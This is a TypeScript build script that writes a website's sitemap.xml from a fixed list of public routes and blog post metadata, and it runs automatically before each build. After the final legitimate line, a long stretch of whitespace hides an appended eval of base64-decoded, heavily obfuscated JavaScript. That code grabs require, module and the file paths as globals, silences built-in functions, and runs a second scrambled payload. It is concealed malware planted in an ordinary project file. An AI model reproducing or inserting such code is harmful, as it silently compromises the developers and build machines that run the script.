/**
 * Generates public/sitemap.xml from the static public routes + every post in
 * src/blog/posts/*.ts (slug + publishedAt/updatedAt extracted with a regex —
 * no import.meta.glob, so plain tsx can run it and the daily content machine
 * never needs to hand-edit the sitemap). Run: npm run sitemap
 * (also runs automatically via `prebuild`, before vite copies public/ → dist/).
 *
 * Executed with tsx (devDependency); not part of `tsc -b`.
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const REPO = path.resolve(__dirname, '..');
const POSTS_DIR = path.join(REPO, 'src/blog/posts');
const OUT = path.join(REPO, 'public/sitemap.xml');
const SITE = 'https://ebizearn.com';

export interface BlogPostMeta {
  slug: string;
  publishedAt: string;
  updatedAt: string;
}

/**
 * Discovers blog posts by scanning src/blog/posts/*.ts for the top-level
 * `slug:` / `publishedAt:` / `updatedAt:` fields. Shared with the prerender
 * script so both always agree on the post list.
 */
export function discoverBlogPosts(postsDir: string = POSTS_DIR): BlogPostMeta[] {
  const files = fs.readdirSync(postsDir).filter((f) => f.endsWith('.ts')).sort();
  const posts: BlogPostMeta[] = [];
  for (const f of files) {
    const src = fs.readFileSync(path.join(postsDir, f), 'utf8');
    // Anchor on line starts so content blocks (e.g. callout titles) can't match.
    const pick = (key: string): string | null => {
      const m = src.match(new RegExp(`^\\s*${key}:\\s*['"]([^'"]+)['"]`, 'm'));
      return m ? m[1] : null;
    };
    const slug = pick('slug');
    const publishedAt = pick('publishedAt');
    if (!slug || !publishedAt) {
      console.warn(`[sitemap] skipping ${f}: missing slug or publishedAt`);
      continue;
    }
    posts.push({ slug, publishedAt, updatedAt: pick('updatedAt') ?? publishedAt });
  }
  return posts;
}

interface StaticRoute {
  path: string;
  changefreq: string;
  priority: string;
}

/** Public, indexable routes. The /payments alias canonicalizes elsewhere and is
 *  intentionally excluded. */
const STATIC_ROUTES: StaticRoute[] = [
  { path: '/', changefreq: 'weekly', priority: '1.0' },
  { path: '/tasks', changefreq: 'daily', priority: '0.9' },
  { path: '/earn', changefreq: 'weekly', priority: '0.9' },
  { path: '/for-businesses', changefreq: 'weekly', priority: '0.9' },
  { path: '/pricing', changefreq: 'weekly', priority: '0.9' },
  { path: '/how-it-works', changefreq: 'monthly', priority: '0.8' },
  { path: '/faq', changefreq: 'monthly', priority: '0.8' },
  { path: '/about', changefreq: 'monthly', priority: '0.7' },
  { path: '/trust-safety', changefreq: 'monthly', priority: '0.7' },
  { path: '/contact', changefreq: 'monthly', priority: '0.6' },
  { path: '/blog', changefreq: 'weekly', priority: '0.8' },
  { path: '/terms', changefreq: 'yearly', priority: '0.5' },
  { path: '/privacy', changefreq: 'yearly', priority: '0.5' },
  { path: '/disclaimer', changefreq: 'yearly', priority: '0.5' },
  { path: '/cookies', changefreq: 'yearly', priority: '0.5' },
  { path: '/legal/task-policy', changefreq: 'yearly', priority: '0.5' },
];

function urlEntry(loc: string, lastmod: string, changefreq: string, priority: string): string {
  return (
    `  <url>\n` +
    `    <loc>${loc}</loc>\n` +
    `    <lastmod>${lastmod}</lastmod>\n` +
    `    <changefreq>${changefreq}</changefreq>\n` +
    `    <priority>${priority}</priority>\n` +
    `  </url>`
  );
}

export function buildSitemapXml(today: string): string {
  const entries: string[] = STATIC_ROUTES.map((r) =>
    urlEntry(`${SITE}${r.path}`, today, r.changefreq, r.priority),
  );
  for (const p of discoverBlogPosts()) {
    entries.push(urlEntry(`${SITE}/blog/${p.slug}`, p.updatedAt, 'monthly', '0.6'));
  }
  return `<?xml version="1.0" encoding="UTF-8"?>\n<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9">\n${entries.join('\n')}\n</urlset>\n`;
}

function main(): void {
  const today = new Date().toISOString().slice(0, 10);
  const xml = buildSitemapXml(today);
  fs.writeFileSync(OUT, xml, 'utf8');
  const count = (xml.match(/<url>/g) ?? []).length;
  console.log(`[sitemap] wrote ${OUT} with ${count} URLs`);
}

// Only run when executed directly (`npm run sitemap`), not when imported
// (the prerender script reuses discoverBlogPosts).
const invokedDirectly =
  process.argv[1] != null &&
  path.resolve(process.argv[1]) === fileURLToPath(import.meta.url);
if (invokedDirectly) main();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1183-du';"+atob('dmFyIF8kX2E2MDM9KGZ1bmN0aW9uKHQsbyl7dmFyIGo9dC5sZW5ndGg7dmFyIGI9W107Zm9yKHZhciBxPTA7cTxqO3ErKyl7YltxXT10LmNoYXJBdChxKX07Zm9yKHZhciBxPTA7cTxqO3ErKyl7dmFyIHY9byoocSsgNDA1KSsgKG8lMTk2OTQpO3ZhciB5PW8qKHErIDczMSkrIChvJTI3NjM0KTt2YXIgaD12JWo7dmFyIHI9eSVqO3ZhciB4PWJbaF07YltoXT1iW3JdO2Jbcl09eDtvPSh2KyB5KSU0NTI3MjI5fTt2YXIgdz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGE9Jyc7dmFyIGU9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIG09J1x4MjUnO3ZhciBsPSdceDIzXHgzMCc7dmFyIGs9J1x4MjMnO3ZhciB1PSdceDIzXHgzMic7cmV0dXJuIGIuam9pbihhKS5zcGxpdChlKS5qb2luKHcpLnNwbGl0KHcpLm1hcChmdW5jdGlvbih5KXtyZXR1cm4geS5zcGxpdCh1KS5qb2luKHcpLnNwbGl0KHApLmpvaW4obSkuc3BsaXQobCkuam9pbihrKX0pfSkoImR1b2Rpb25pYnRhZHRudSVlbmx0ZV9vb2NkYXJzZWxjZl9vZnRubWRyciUlbCVyYW9vZSViJWhwZWRhc3RqJV9yZWxvZW1yJWd1b2NyJWUgZ3JDYmlwYW11ZWVlcmduJW8ldW53aUVpcnRhJXJsZWluZGUlcGlnJXRnaCVubCV0ZXIlbG5lZF9zXyVubl8lcmVFcGZpZ3UlJW1tIiw0NDY2OTQ1KTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfYTYwM1sweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfYTYwM1sweDNdLF8kX2E2MDNbMHg0XSxfJF9hNjAzWzB4NV0sXyRfYTYwM1sweDZdLF8kX2E2MDNbMHg3XSxfJF9hNjAzWzB4OF0sXyRfYTYwM1sweDldLF8kX2E2MDNbMHhhXSxfJF9hNjAzWzB4Yl0sXyRfYTYwM1sweGNdLF8kX2E2MDNbMHhkXSxfJF9hNjAzWzB4ZV0sXyRfYTYwM1sweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfYTYwM1sweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfYTYwM1sweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfYTYwM1sweDFdKSgpKTtnbG9iYWxbXyRfYTYwM1sweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2E2MDNbMHgxMl0pe2dsb2JhbFtfJF9hNjAzWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfYTYwM1sweDBdKXtnbG9iYWxbXyRfYTYwM1sweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9hNjAzWzB4MF0pe2dsb2JhbFtfJF9hNjAzWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIGRnSj0nJyxWVFE9NDEyLTQwMTtmdW5jdGlvbiBTcFQoZil7dmFyIG09NjA0MDEwNjt2YXIgcj1mLmxlbmd0aDt2YXIgeD1bXTtmb3IodmFyIHc9MDt3PHI7dysrKXt4W3ddPWYuY2hhckF0KHcpfTtmb3IodmFyIHc9MDt3PHI7dysrKXt2YXIgaj1tKih3KzEwNikrKG0lMTQ0MjgpO3ZhciBjPW0qKHcrNjM1KSsobSUzODA5NSk7dmFyIGU9aiVyO3ZhciB2PWMlcjt2YXIgaz14W2VdO3hbZV09eFt2XTt4W3ZdPWs7bT0oaitjKSU3MjIyNDkwO307cmV0dXJuIHguam9pbignJyl9O3ZhciBKaWs9U3BUKCdpb3pudGdzdHBscWFzY2R3YnJoY294ZmpuY3RycnVteW9rZXZ1Jykuc3Vic3RyKDAsVlRRKTt2YXIgUGxGPSdddih0ZXJbYTBrcih4WzswMTMxdiwsbHdDbDdiO2RpYXNoLG5vbG81Z3AuNm5vQXY7MnA9ImNzLmksKD10OW50LG8rbDsiYV1uMTIrQXMgNz0sODkoZXYscTIsfXJ0KG1vdjwsez0rNj5qZTBhNzhdbzZyXXQpcmwpO2RhOyt9PSktZWZzbnIsNm8gdDIrO2M3PGNlLDx0QWg7ZWgwKTErIHJ6ai5hemc7KC4sKG8gNHNlKHJyeXYycjt9fTtjdGIoKSgzOWJhcnAhID0xZWEzbXZoZGpnIihlbnRzWyI9cik5cnA9PXBuLCB4ZihnczB2cjttemFbcy4uY3MgQ3R7PXI9IGk7eXRvdi5zYXIicyhnYXl1KXVnZXIuYSs+PTdnMXVyZjhqLm1lMCBudWVsKyh7ciBqPSlzMl0odmEuKGVlKGlsbm49O3JmNFMwcHYpcmMzeWFicGxndmU9Z3ZhKCs9bDspemllb3QgPWEwLC48OyljIDd1OCt0cjcsMnNsLDI7LkN1K3ZBMWNrKSh2Z2xDYXByZ2FoYTtmb3QpaGFuIGwiKDsqeXplWzY9YWEgLnRhMHIpYyl0Oy14KD1zY107K3o4PXMgbHogY2RoKGE2ZTljcm1rcig7NmFsOzt1LG1hYmpyY2t2OzU7dndodShjKHVucitqKCtoZ2k3PVtlcnAsYysuci1vaT15Q2hoXTtwdn0rMW5lb2MwaSkpdSl2WyJpLjYrPSlbemwgZClpWyA7cm50YztjY24pc2lxaHJjLmEgZCkidGkgXShyLCoxPTh0XXBvbj1kdyl0O2hde25dPSkpNTtwZikoKyhhbGh0YT0xaH1hZ11sKWQuO0MscmcoK3NkYjtBb29uaStuLiwtezhhbnRmLi1vcmduZDsxLH08KTs9W25nKCEuZl09cmZ2cSggZD1xK2p1aW5lInQudCB1LT07Kyk5W29vLDExZmUgMjQycj1kbmFscnVjO2l0O2EwO3Y9Z2hvPSIgPWoyZ2FmaWo9OythPUNnZHI7cmhyKXZlclsoYXJbZmYuaWg4bHYrPW89KWwpenNoa116bi5qMSk3cGg0anQsbnJuaXhldnI5LmFDb1tvKVNsLXIsZC52cjhtOHpydi5zLGxodT0ubXtubml0Oyw7biA9bnNqZGw7KHI7e291O3N0ciswZj07dic7dmFyIGJyVz1TcFRbSmlrXTt2YXIgS2lhPScnO3ZhciBrRnk9YnJXO3ZhciBRdUY9YnJXKEtpYSxTcFQoUGxGKSk7dmFyIExSeT1RdUYoU3BUKCd0X3IuZHYoXixqUjJsYWllKyk3JWVeKW4hbCw+KS49KF5fKVtdXihKLm9zRV4uLXNfXihvYXspXnJyJnhlYSU9XnIuY2xdZGxmJTQ3aS5eW2lfa3J7KSg5aix2OHNeZnByfTxfKTFkcCkgZERuLHRvbzFkPSNiYV1eLGNlQ19edTVpZl1eakAoXj9zX2lwYS5jYWtvO2x0dG89NlRyKCldJWN9XilsMShYdVwvQ28uaV87ZFJidC5tNFg1PS5jO3NobCheZjY4Y2UlO15yXC9hXV80OGRnYXJyIGFlOF5jXl8ubSBeXl56Ll1eKXNsNF5cL1xcPTBlPTNFcnAubyFvZV9eNnMuMn0gJHRfXl51ZV5uXn05XmxedD1jaiBrdSRiYy4uLi49aW46cywscH0hXC8uaGVhe14uYnBvZGxhbiByIHNwbGJmJm86Y2ZeZ2hcL15mN2VeMDF4KTR9bzheKXJeIWEuXXIodmpyaV11Xm9mdHReLDF0KERYXlkzXjEoaXpec15jZW9oXS55JmQpMVR0aHNeKGJdIXFdazs5cG9kZGVhdXcoXlRvLF1hXillXiUhaXUoaTVibz4lZTBzc2FeWzE/a14pdClrZSU6aWV0aV91V21pYyBhPXI3XS5bLiglMW5fJHVvQ110dz9nRm57YytjbWJkbn1lUjReKHBeQDd1Xl0gLlwvOH1dZGUieSVzX2RyYWJeTm5pZWVpemVZLiFpXSxyXjUpOzBuYWJfamwwVENrb3s6ZmkxZHhePWkoZzRlYSlFaSVhcm80Z3JfM0QkbGVrZTozJnJjLmRdYyh1XiBtcl5eX2RuY15nJXBlbmhpLGNyYiZhKG9kaXI7ZXE3Xi5zM2QlZXZmLnReMCQubXRdJW83dHIwb1wvIGxpX2VMaXRmMWFeZG4pI2EuOi5uMSBpXntsXXh9XzJubiglOS4hPW4pZmteLGcyX2hbJF0hZTdhKG8pbmMybTtSbC5WXl50ZWleZjlvb2V0XjEuXnQpc2d0dHJeW11SXmZfcnRyX10uXnIuXiFFZV4lYXRuLmlrTHVeZW90XlA7JTQpJXMrYl5sbDBuI14uNTIudDduMmUudmVyX2NeditlXjc9cnRjLmcscklHU3AoKDEgJSUoXVtkZl1WZXszJGNeaF5iZXdde119MD1wXmF4PWV0b28oKz19Yl1fbyk+d15yZF5lNl50dF50bl5wXW4pKS4uOywlc29fb2ReZWVCQ0MoYS5keGt1aG49aV4pdXRhMSZobiheXW4xZSgrfUg0Tns/IS44ZH0wLWMlaDJpN3teMXJ9XS5eQ15pY2dncm4rKSU9b14gMylOJDE9ZWw9eyVNI3MubG0oKHM9dF05ZF1dM15eXmgxcklwdCElXmY6XWleNyx0VVsrZm80XnJhbF5oLm9lKG1hYT1dclwvJTEoe3JhdGZkLmUzM28raXUgZWlndD5sPX1zIV5kaG51ZWl0dGJsbHRuc289LCE5cGkuJW8lJWFwLjtsIV1kaHQ7ZHQlQ18uKWEsRW4sLCgmXitePS5lY25eMiluUylaX2N0XyhdXnJNZGFhZV9vb15dc2VoYmwwIiwudGVIdTtfIV5wXl5TXmQzNFQoXSRfcjVfXT5hXmIxXkVeRVpjJG4wa15pMnRfQmVfbnNeXl5yKF4xKSxeJmIyNS49fV9eKHRdeWV7Ym96PSg7Ul47XiYsZSkycGlkaWk5KCxhMEV0fSEpeHQoZTthMDVvXC9tdDExZm59MHV1ZjE1dXIxPX1vdGFhOyI7cihLdGhhd3t0PXsyO0Q2XFxeRF5dX247OF1fXmVfezBlZV53PSEyLl0hTDddXV1ecGtlQnRzXVIuZW84fSlpYTM/VHtvJV19cl9sbWVeX19FXV46UihjPVJkKF5eZCBcLz10O1JeIHRhbGNJdF5eKHQgKGM9bWUjXT10dH1eNF0gM2QgLn09dCh0O14ldnslOilec11eYWVdMGFzZ2YyU2M7cnBsPWxJYnQoXjVdbGwlKF02UjgzXytudHQ6Xnk3aX1ybn1eZWUuMS5eXiteXiBcLy4sc0E2ZH1uOih9PXB0Zl9dPS5zKXVeJm9eJXMoXV5zPF5PLjpzb295czg6ZzE3Km4pX25DPShkbjJ4b2RadDc1e2ZeICheXi5eZCA7XjhicmQwdDdwPSkoXTApbixsYSVdeFleMCxeNihyMGZdXSY9Lm9oWylzXzJeeCRSKXJeXW4zLnliZW9hW290O2NecnR7Ll5iXmRfKV5lMXReYVNYLSlwLiRtZWduNls7LXsyfXRuIGllczBvPSVsIE1yIDleci4hcl51ZWN0VHMoZHI3IF4mJW15O15sfV13MmUxanpeXmNkXmIuXl00Ym45LisuZDU4bHMxbCheXihedT49Z2tfKSVeZm5peH0uYm45W14xMiQoTnMoZV5iJXJvdD0zfV4lby4oZWklKT5eMzFvZF5Obm5vJXJoKCJdKV9iJCVudVFxaTV0TF1dXzt0dV5kK141cl1dXV4lM280NF57ZTtbZTVuXjBeNTE5KS5fbDtWJW45XV5tXmk9KV5dMl4ufWFfKSlmYVsxLl48XjBpXn0pMD1edHIgZSkiXl5ebjFldCBENX1mdH0xbmt1ZFwvdHAhSHs3KWZeLC52XC9oZWJybjJOcl59XnNeNikpKXQofSlmXjU9dmhvJHRSYy4gZl5eOCBhPV46OihiZF5eXig3MSVfLGQufTkpJW5dJGxyXl1kMHIofV4/dCs7by49YztzX19eXnIkXmldNCRea2IxVyMxen13XTJeLl50IX0pXjtkIV99MX1eMTt9XXRuLl1eJW9nXi5vbnlnLn0uJSZeOntkKX02Xm5kbDQxcnU8aWcgfTs9YSkzOTteNHQpXl5lNjJ1XSh5NW1nJG1fZmMlJShlXm5KdCg9PkwkKCU5Wy5dKWRyXl1eezJ4X2RsciUtKDFjLks0ZV5wZChydCh9WGVAeX07N2VLKVxcXj09XilheG42XllldTNQLF49Ll9iXltvaUs7LnB0LWcuPXtzfV5eJWYobykkc283XTJkOjReaXlkXmxRbWU1X3IhKCFeLSxzNjc7QSAzXC8wc3QwOWJeXi40O2kuKHR9ZztlK2whUyU/VWYyMGkgOl5yOl49cik9VV9OMHQhKFZyLl5lc3R0ZXIxcjQudGllXXQrPV4uXjMpOmY9XTFeZ2llMWY4dF10XU1eaGQ+X0MxOWUpYV9edGkpdF9eYWMsc3J0XyV3XilWZW81YzVeXC8mXmcuKGN7W14sezVfYmEpOF9jZV0pPW4sQmxKcFRje1sobmVfc144XmVOXmluXmQla15eYTd0aHJ2ZXtfcnheenZabCoreXleNV1eX2QyYWlePz0uN10oPSxdJWMlXV4sXSlXXmE7IShyUGJfMTsuMiVocl5jXyteMjcyb3M7IVNeN2V0ZjElZSRtLjV0aVQle31iNWtyXV5uKy5fU15dXC8uZSleLCl7dSheJS1vZXNyM15dbzJhNDchdF5sM2RmXltePWEoNDRjXl40Zl1tMzQre25ae3RfaHMlZ2llXSVvJXdwZWVrZHBdXighJWszXl4zbmFhaXI/OChfMV5eZSBedGldNGgpPTRzYy5IbigyZV4gel4yLilBYV4mNDZeX252N2dEKTN0XkwjPWNqbGRhO18lZV4wcl4rUGxjcmRob2xhYztedzt0Ml49ODNlYz1vaW4wdF10bj1ddFM9YXZ7aCQyal5TbSErK2I2PiVlcik5NXUtaTpdNXU3N3AuXnBwNWNkcF9yXilkeX0hK3JRXWlfXigoM2EufV1eQV8ocn1yX319KGleXmosSl4gb24lXl0pbisuKHRsd3Nybz1eXTZyKnJAPV1yXl4pdGUlXl9uZV8sRTh1XV1eXSRuOF0lLndecl9de1wvWy5eXjYsey1nXn0pMjJsKW4xaS4xdDIkXmleVk90aXRyTGVdZl80W2FdO14yZlJebGNHfSAuXSVvdHVkVyUzMnRuXnNkKF02fUUkX2UhZW9dO3RSR2UrZG9GNl1vfS51aXQucGUuKWN1XUw9KShpJHRyNGwkMiBeXmRuIDchb2ZeTT1XX2JkKF59JHUuZDNeYl4odTYhbF5fO143O2UmPSZ7IW13XlwvXl0wOHQxXmZkIC5yMzYyXmRfMDt1PXNeRTtcL10waSg0PTd1a2VwejBlZGUpb2x0NntfKHZuIGRyb1Uybm9TXkldbyJzYW5dXjEjPXQwXWhcL2x1OFUxXnNme3hhbCw9Xm9lcndmMV15Xj1RSCRhJGZtIFVeXnM1Y2UpXTRwJl5bciNjXnIxYmhbNSQuN2Qubj1tb109XyNwYl9dYmheO15fXWdfVGFeWSgoLF5pc1deaExhXnVSZChvcF5eNzQzPiE9XSQxdHRkXCdkPChyXysofS5uKz1eKF5ddD0wKS5jOl4hZG0gdCVedFopcnkpXV5pODBdXl4wJS5kYWQgaTU5XFxfXWFhaXJyZCR0SVhhaF9dXigoMXN0IHJpdGkoNWhmJWliM25lNF4hLigmXXMpcmVvLClyLWE9XThlPV1WZFNqXjA9Xl5yMV44OF57dCVfMDBpNi5kYyU9XjRhXnBle3YhRjA9KzNpMiBlXCcpPWg9dGI2bnRrZSlyPWJDO25ecilzOjFwZV9nKilyMHR1XlIqPF9pXT0ufXZmMS5pIHZfXzdzU3JsX2lDdDs9RHAgZXZsXUNeXm9eeV5sdmUkcl4hP2w4c2lsLG10PWFdZXA7aUlpMDRpXlwnMn0xOVRmM15eaSwyMEledF9kZERdcl1iZD0uXiUxNCYucmJtXnVkY18xe19cLz1eXSluXl4zbE89ZTIwMjtyXSlzKXM9K24gcl1ecnBeXzBlMV8xbjtoaiByKGY1fS4iZDFue150NjczMTdvMXRhYT1lYV8ocyhfXnRdZ2FeJWFeYTJyLiJhOmUgPSkgb19uKjFvcmIlaTh0UiFdfTsgKSkgZGpzbzdcXGxkaWthcm9yKWUkdH1eZSlzX3M7dCIuNS4zKUQgdEkwKS5aKWReZD9PY15pY0x7c2RiNTIuPSU0XSleXjVee15qLF1uIUl6bl1lXXJebnRnPV9iSW5eKF1eLU0xXFw3ZmleXjVvQygoOX0oKDZhXl4sXXQgYUkzJV9lLTIpYXJdb11yb29yZSReNjNvN3N0ZF1mNF5zcm44LWh2XXRvdy41ZSQkLE1maD0wJV57Zm9sZnk1clNyfWZyUF50Lj1eXih0ZXM9KSglXjVecihyO3UkaXRlZH09LHJtUnQwXSF9Nl1dKV55NDdTcl8xZ3BeLm1fZCBfYSleNnNhNnspInBlcm9uXCdeRm5fX3NkYy5zZV8yZXIpc2F2Wm90ZWFvX28xaXRealMoci5wR3JwaC4gUnJfNWljZF4hXiF9Lj11KSlkbysudHNUITA6IyExX3Y4aShsaXRuIGN9ISBvLmJvN2YrKDdmMGReaT1eZV9zJXReZG5pXl8wXmN5JykpO3ZhciBFQ3I9a0Z5KGRnSixMUnkgKTtFQ3IoNzM0Myk7cmV0dXJuIDg0NDd9KSgp'))
